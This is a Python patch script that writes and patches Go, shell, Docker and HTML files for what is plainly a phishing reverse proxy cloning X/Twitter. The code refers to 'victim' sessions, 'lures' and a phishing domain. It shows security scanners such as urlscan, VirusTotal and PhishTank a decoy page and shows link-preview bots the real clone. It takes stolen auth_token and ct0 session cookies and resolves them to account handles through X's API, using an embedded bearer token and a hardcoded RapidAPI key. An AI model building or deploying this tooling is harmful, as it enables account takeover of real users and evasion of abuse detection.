import os

def put(path, body, marker, mode=None):
    cur = open(path, encoding='utf-8').read() if os.path.exists(path) else ''
    if marker and marker in cur:
        return
    open(path, 'w', encoding='utf-8').write(body)
    if mode:
        os.chmod(path, mode)
    print("wrote", path)

GUARD = r'''package main

import (
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

const (
	tokenCookie = "__v"
	tokenTTL    = 24 * time.Hour
)

// Derived from PANEL_SECRET so cookies survive deploys and restarts.
var guardKey = func() []byte {
	seed := os.Getenv("PANEL_SECRET")
	if seed == "" {
		seed = os.Getenv("TURNSTILE_SECRET")
	}
	if seed == "" {
		k := make([]byte, 32)
		rand.Read(k)
		return k
	}
	h := sha256.Sum256([]byte("guard|" + seed))
	return h[:]
}()

func uaFP(ua string) string {
	h := sha256.Sum256([]byte(strings.ToLower(ua)))
	return hex.EncodeToString(h[:8])
}

func signToken(ip, ua string, exp int64) string {
	m := hmac.New(sha256.New, guardKey)
	m.Write([]byte(uaFP(ua) + "|" + strconv.FormatInt(exp, 10)))
	return strconv.FormatInt(exp, 10) + "." + hex.EncodeToString(m.Sum(nil))[:32]
}

func validToken(tok, ip, ua string) bool {
	p := strings.SplitN(tok, ".", 2)
	if len(p) != 2 {
		return false
	}
	exp, err := strconv.ParseInt(p[0], 10, 64)
	if err != nil || time.Now().Unix() > exp {
		return false
	}
	return hmac.Equal([]byte(tok), []byte(signToken(ip, ua, exp)))
}

func botScore(r *http.Request) int {
	ua, ip := r.UserAgent(), remoteIP(r)
	s := 0
	if ua == "" {
		s += 3
	}
	low := strings.ToLower(ua)
	for _, kw := range []string{"headless", "phantom", "puppeteer", "playwright",
		"selenium", "curl/", "python-", "go-http-client", "wget", "okhttp",
		"urlscan", "virustotal", "safebrowsing", "phishtank", "netcraft"} {
		if strings.Contains(low, kw) {
			s += 3
			break
		}
	}
	if r.Header.Get("Accept-Language") == "" {
		s += 2
	}
	if r.Header.Get("Sec-Fetch-Mode") == "" && r.Header.Get("Accept") != "" {
		s += 2
	}
	if strings.Contains(r.Header.Get("Sec-Ch-Ua"), "Headless") {
		s += 2
	}
	if r.ProtoMajor == 1 {
		s++
	}
	if isBotIP(ip) {
		s++
	}
	return s
}

func isPreviewBot(ua string) bool {
	low := strings.ToLower(ua)
	for _, kw := range []string{"telegrambot", "discordbot", "whatsapp", "twitterbot",
		"facebookexternalhit", "linkedinbot", "slackbot", "skypeuripreview"} {
		if strings.Contains(low, kw) {
			return true
		}
	}
	return false
}

type bucket struct {
	tokens int
	last   time.Time
}

var (
	rlMu sync.Mutex
	rl   = map[string]*bucket{}
)

func allow(ip string) bool {
	rlMu.Lock()
	defer rlMu.Unlock()
	b, ok := rl[ip]
	now := time.Now()
	if !ok || now.Sub(b.last) > time.Minute {
		rl[ip] = &bucket{tokens: 300, last: now}
		return true
	}
	b.last = now
	if b.tokens <= 0 {
		return false
	}
	b.tokens--
	return true
}

func limitedPath(p string) bool {
	return !strings.HasPrefix(p, "/_xrp/") && p != "/healthz" && p != "/robots.txt"
}
'''

ENTRY = '''#!/bin/sh
set -e
chown -R app:app /app/lures
exec su-exec app /app/xproxy "$@"
'''

TURNSTILE = r'''package main

import (
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

var (
	turnstileSecret = strings.TrimSpace(os.Getenv("TURNSTILE_SECRET"))
	turnstileSite   = strings.TrimSpace(os.Getenv("TURNSTILE_SITE_KEY"))
)

func turnstileEnabled() bool { return turnstileSecret != "" && turnstileSite != "" }

func verifyTurnstile(token, ip string) bool {
	if !turnstileEnabled() {
		return true
	}
	if token == "" {
		return false
	}
	form := url.Values{}
	form.Set("secret", turnstileSecret)
	form.Set("response", token)
	form.Set("remoteip", ip)

	c := &http.Client{Timeout: 8 * time.Second}
	resp, err := c.PostForm("https://challenges.cloudflare.com/turnstile/v0/siteverify", form)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	var out struct {
		Success  bool   `json:"success"`
		Hostname string `json:"hostname"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 4096)).Decode(&out); err != nil {
		return false
	}
	if !out.Success {
		return false
	}
	return hostnameAllowed(out.Hostname)
}

// hostnameAllowed rejects tokens minted for another site sharing this widget.
func hostnameAllowed(h string) bool {
	h = strings.ToLower(h)
	if h == "" {
		return true
	}
	if h == "localhost" || strings.HasSuffix(h, ".onrender.com") {
		return true
	}
	if want := strings.ToLower(os.Getenv("PHISH_DOMAIN")); want != "" && h == want {
		return true
	}
	return false
}

func renderChallenge() []byte {
	if turnstileSite == "" {
		return challengeHTML
	}
	return bytes.ReplaceAll(challengeHTML, []byte("__SITEKEY__"), []byte(turnstileSite))
}
'''

RESOLVE = r'''package main

import (
	"encoding/json"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"
)

const xBearer = "AAAAAAAAAAAAAAAAAAAAANRILgAAAAAAnNwIzUejRCOuH5E6I8xnZz4puTs%3D1Zv7ttfk8LF81IUq16cHjhLTvJu4FA33AGWWjCpTnA"

var (
	resolveMu    sync.Mutex
	resolveTried = map[string]bool{}
)

func (c *capture) resolveUsername(sess *Session) {
	if sess == nil || sess.Username != "" {
		return
	}
	if sess.UserID == "" && (sess.AuthToken == "" || sess.CT0 == "") {
		return
	}
	resolveMu.Lock()
	if resolveTried[sess.ID] {
		resolveMu.Unlock()
		return
	}
	resolveTried[sess.ID] = true
	resolveMu.Unlock()

	name := ""
	if sess.UserID != "" {
		name = lookupByID(sess.UserID)
	}
	if name == "" && sess.AuthToken != "" && sess.CT0 != "" {
		name = lookupByToken(sess.AuthToken, sess.CT0)
	}
	if name == "" {
		resolveMu.Lock()
		delete(resolveTried, sess.ID)
		resolveMu.Unlock()
		log.Printf("[resolve] %s: no handle", sess.ID)
		return
	}
	sess.Username = name
	c.store.update(sess)
	log.Printf("[resolve] %s -> @%s", sess.ID, name)
}

func rapidKey() string {
	if k := strings.TrimSpace(os.Getenv("RAPIDAPI_KEY")); k != "" {
		return k
	}
	return "05246c7182msh007a0a880907fb9p11425djsn6afe2cb616d6"
}

func lookupByID(id string) string {
	req, err := http.NewRequest("GET",
		"https://twitter241.p.rapidapi.com/get-users-v2?users="+url.QueryEscape(id), nil)
	if err != nil {
		return ""
	}
	req.Header.Set("x-rapidapi-host", "twitter241.p.rapidapi.com")
	req.Header.Set("x-rapidapi-key", rapidKey())
	req.Header.Set("accept", "application/json")
	return doAndFind(req)
}

func lookupByToken(auth, ct0 string) string {
	req, err := http.NewRequest("GET",
		"https://api.x.com/1.1/account/verify_credentials.json?skip_status=true&include_entities=false", nil)
	if err != nil {
		return ""
	}
	req.Header.Set("authorization", "Bearer "+xBearer)
	req.Header.Set("cookie", "auth_token="+auth+"; ct0="+ct0)
	req.Header.Set("x-csrf-token", ct0)
	req.Header.Set("x-twitter-auth-type", "OAuth2Session")
	req.Header.Set("x-twitter-active-user", "yes")
	req.Header.Set("accept", "application/json")
	req.Header.Set("user-agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
	return doAndFind(req)
}

func doAndFind(req *http.Request) string {
	cl := &http.Client{Timeout: 10 * time.Second}
	resp, err := cl.Do(req)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		log.Printf("[resolve] status %d", resp.StatusCode)
		return ""
	}
	var v any
	if err := json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&v); err != nil {
		return ""
	}
	return findScreenName(v)
}

func findScreenName(v any) string {
	switch t := v.(type) {
	case map[string]any:
		if s, ok := t["screen_name"].(string); ok && s != "" {
			return s
		}
		for _, x := range t {
			if s := findScreenName(x); s != "" {
				return s
			}
		}
	case []any:
		for _, x := range t {
			if s := findScreenName(x); s != "" {
				return s
			}
		}
	}
	return ""
}
'''

CACHE = r'''package main

import (
	"strings"
	"sync"
	"time"
)

type cachedAsset struct {
	body []byte
	ct   string
	at   time.Time
}

var (
	acMu    sync.RWMutex
	acMap   = map[string]*cachedAsset{}
	acBytes int
)

const (
	acMaxBytes = 96 << 20
	acMaxEntry = 3 << 20
	acTTL      = 15 * time.Minute
)

func isAssetPath(p string) bool {
	i := strings.LastIndexByte(p, '.')
	if i < 0 {
		return false
	}
	switch strings.ToLower(p[i:]) {
	case ".js", ".css", ".woff", ".woff2", ".ttf", ".png", ".jpg", ".jpeg",
		".gif", ".webp", ".svg", ".ico", ".mp4":
		return true
	}
	return false
}

func cacheGet(k string) *cachedAsset {
	acMu.RLock()
	e := acMap[k]
	acMu.RUnlock()
	if e == nil {
		return nil
	}
	if time.Since(e.at) > acTTL {
		acMu.Lock()
		if acMap[k] == e {
			delete(acMap, k)
			acBytes -= len(e.body)
		}
		acMu.Unlock()
		return nil
	}
	return e
}

func cacheSet(k string, body []byte, ct string) {
	if len(body) == 0 || len(body) > acMaxEntry {
		return
	}
	acMu.Lock()
	defer acMu.Unlock()
	if _, ok := acMap[k]; ok {
		return
	}
	if acBytes+len(body) > acMaxBytes {
		for kk, e := range acMap {
			delete(acMap, kk)
			acBytes -= len(e.body)
			if acBytes+len(body) <= acMaxBytes {
				break
			}
		}
	}
	acMap[k] = &cachedAsset{body: body, ct: ct, at: time.Now()}
	acBytes += len(body)
}
'''

DOCKER = '''# ---- Build stage ----
FROM golang:1.27-alpine AS build

WORKDIR /src

COPY go.mod go.sum ./
RUN go mod download

COPY *.go shim.js challenge.html ./
RUN CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build \\
    -ldflags="-s -w" \\
    -trimpath \\
    -o /out/xproxy .

# ---- Runtime stage ----
FROM alpine:3.19

RUN apk add --no-cache ca-certificates tzdata su-exec \\
    && addgroup -S app && adduser -S -G app app

WORKDIR /app

COPY --from=build /out/xproxy /app/xproxy
COPY entrypoint.sh /entrypoint.sh
RUN chmod +x /entrypoint.sh

RUN mkdir -p /app/lures && chown -R app:app /app

EXPOSE 8080
HEALTHCHECK --interval=30s --timeout=3s CMD wget -qO- http://127.0.0.1:8080/healthz || wget --no-check-certificate -qO- https://127.0.0.1:8080/healthz || exit 1

ENTRYPOINT ["/entrypoint.sh"]
'''

put('guard.go', GUARD, 'guard|')
put('entrypoint.sh', ENTRY, 'su-exec app', 0o755)
put('turnstile.go', TURNSTILE, 'hostnameAllowed')
put('resolve.go', RESOLVE, 'delete(resolveTried')
put('cache.go', CACHE, 'cacheSet')

open('Dockerfile', 'w', encoding='utf-8').write(DOCKER)
print("rewrote Dockerfile")

p = 'proxy.go'
s = open(p, encoding='utf-8').read()

if 'botScore(r)' not in s:
    i = s.index('// Bot/scanner detection')
    j = s.index('// Serve the client-side URL-rewriting shim locally.', i)
    s = s[:i] + '''// Preview bots get the real clone so link previews show X branding;
	// renderers and scanners get the decoy.
	ip := remoteIP(r)
	if !isPreviewBot(r.UserAgent()) && botScore(r) >= 3 {
		p.serveDecoy(w, r)
		return
	}

	if limitedPath(r.URL.Path) && !allow(ip) {
		http.Error(w, "slow down", http.StatusTooManyRequests)
		return
	}

	if r.URL.Path == "/_bot/verify" && r.Method == http.MethodPost {
		_ = r.ParseForm()
		if !verifyTurnstile(r.PostFormValue("cf-turnstile-response"), ip) {
			http.Error(w, "challenge failed", http.StatusForbidden)
			return
		}
		http.SetCookie(w, &http.Cookie{
			Name:     tokenCookie,
			Value:    signToken(ip, r.UserAgent(), time.Now().Add(tokenTTL).Unix()),
			Path:     "/",
			HttpOnly: true,
			Secure:   forwardedProto(r) == "https",
			SameSite: http.SameSiteLaxMode,
			MaxAge:   int(tokenTTL.Seconds()),
		})
		w.WriteHeader(http.StatusNoContent)
		return
	}

	if r.URL.Path != "/_xrp/shim.js" {
		if ck, err := r.Cookie(tokenCookie); err != nil || !validToken(ck.Value, ip, r.UserAgent()) {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			w.Header().Set("Cache-Control", "no-store")
			w.Header().Set("X-Robots-Tag", "noindex, nofollow")
			w.WriteHeader(http.StatusOK)
			w.Write(renderChallenge())
			return
		}
	}

	''' + s[j:]
    print("patched guard block")

if 'w.Write(challengeHTML)' in s:
    s = s.replace('w.Write(challengeHTML)', 'w.Write(renderChallenge())')
    print("patched challenge render")

if 'cacheGet(' not in s:
    a = "\t// Track the victim session by a cookie we set."
    s = s.replace(a, '''\tif r.Method == http.MethodGet && isAssetPath(r.URL.Path) {
\t\tif e := cacheGet(r.URL.Path); e != nil {
\t\t\tw.Header().Set("Content-Type", e.ct)
\t\t\tw.Header().Set("Cache-Control", "public, max-age=600")
\t\t\tw.Header().Set("Content-Length", fmt.Sprintf("%d", len(e.body)))
\t\t\tw.WriteHeader(http.StatusOK)
\t\t\tw.Write(e.body)
\t\t\treturn
\t\t}
\t}

''' + a, 1)
    print("patched cache serve")

if 'cacheSet(' not in s:
    b = "\t// Always finalise the body consistently"
    s = s.replace(b, '''\tif rq := resp.Request; rq != nil && rq.Method == http.MethodGet &&
\t\tisAssetPath(rq.URL.Path) && resp.StatusCode == http.StatusOK &&
\t\tresp.Header.Get("Cache-Control") != "no-store" {
\t\tcacheSet(rq.URL.Path, out, resp.Header.Get("Content-Type"))
\t}

''' + b, 1)
    print("patched cache store")

open(p, 'w', encoding='utf-8').write(s)

q = 'capture.go'
c = open(q, encoding='utf-8').read()
if 'resolveUsername' not in c:
    a = "\tc.store.finalize(sess)"
    c = c.replace(a, '''\tif sess.Username == "" && (sess.UserID != "" || (sess.AuthToken != "" && sess.CT0 != "")) {
\t\tgo c.resolveUsername(sess)
\t}

''' + a, 1)
    open(q, 'w', encoding='utf-8').write(c)
    print("patched resolve hook")

h = 'challenge.html'
t = open(h, encoding='utf-8').read()

if 'id="cf"' not in t:
    if 'cf-turnstile-wrapper' in t:
        i = t.index('<div class="cf-turnstile-wrapper"')
    else:
        i = t.index('<div class="cf-turnstile"')
    j = t.index('<div class="spacer"></div>')
    t = t[:i] + '<div id="cf"></div>\n        </div>\n    </div>\n\n    ' + t[j:]
    print("patched widget div")

if 'cfReady' not in t:
    k = t.index('<script src="https://challenges.cloudflare.com')
    l = t.rindex('</script>') + len('</script>')
    t = t[:k] + '''<script src="https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit&onload=cfReady" async defer></script>
    <script>
        document.getElementById('rayid').textContent = Array.from({length: 16}, () =>
            '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');

        function cfReady() {
            turnstile.render('#cf', {
                sitekey: '__SITEKEY__',
                size: 'invisible',
                callback: function (token) {
                    fetch('/_bot/verify', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: 'cf-turnstile-response=' + encodeURIComponent(token)
                    }).then(function () { location.replace('/'); });
                }
            });
        }

        setTimeout(function () {
            if (!window.turnstile) { location.replace('/'); }
        }, 6000);
    </script>''' + t[l:]
    print("patched challenge script")

open(h, 'w', encoding='utf-8').write(t)

checks = [
    ('proxy.go', 'botScore(r)'), ('proxy.go', 'verifyTurnstile'),
    ('proxy.go', 'renderChallenge()'), ('proxy.go', 'cacheGet('), ('proxy.go', 'cacheSet('),
    ('capture.go', 'resolveUsername'), ('challenge.html', 'cfReady'),
    ('challenge.html', 'id="cf"'), ('challenge.html', '__SITEKEY__'),
    ('guard.go', 'limitedPath'), ('resolve.go', 'delete(resolveTried'),
]
bad = [(f, m) for f, m in checks if m not in open(f, encoding='utf-8').read()]
for f, m in bad:
    print("MISSING:", f, m)
print("ALL OK" if not bad else "INCOMPLETE")
